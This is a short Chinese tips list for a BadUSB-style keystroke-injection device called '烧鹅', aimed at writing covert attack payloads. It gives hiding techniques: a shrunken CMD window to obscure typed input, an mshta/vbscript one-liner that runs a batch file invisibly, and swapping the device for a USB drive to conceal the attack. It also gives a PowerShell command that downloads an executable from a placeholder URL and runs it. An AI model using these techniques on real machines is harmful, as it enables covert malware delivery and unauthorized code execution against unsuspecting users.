# 烧鹅Tips
   1. 如果经常编译Payload比较慢的话，建议安装Arduino 1.06

   2. SD+Keybord类型，因为SD的驱动问题，需要加载很久，经常导致烧鹅第一次执行失败。需要第一次设置足够长时间的延时，等待SD驱动加载。

   3. `cmd.exe /T:01 /K mode CON: COLS=16 LINES=1 `//开启极小的CMD窗口，设置文字和背景对比度尽可能相近，达到隐藏输入的目的。XP和win7的COLS最小可以到14，win8以上最小为16，为了兼容，统一使用16

   4. 推荐 烧鹅+U盘 这种方式，烧鹅写bat执行之后，就拿掉。后面U盘上场，达到完全隐藏的目的

   5. `mshta vbscript:createobject("wscript.shell").run("x.bat",0)(window.close) `//可以直接在cmd里面调用vbs来隐藏执行bat

   6. 原则上，所有需要延时操作之前都要释放按键，不然在延时的时候会一直发送上一个按键。（特殊需求除外）

   7. 烧鹅采用AT90USB1286芯片，主控频率16Mhz，读写大文件的时候SD卡会比较慢，所以建议使用U盘

   8. win7以上用这个姿势下载执行：`powershell (new-object System.Net.WebClient).DownloadFile('URL地址','xx.exe') && xx.exe`
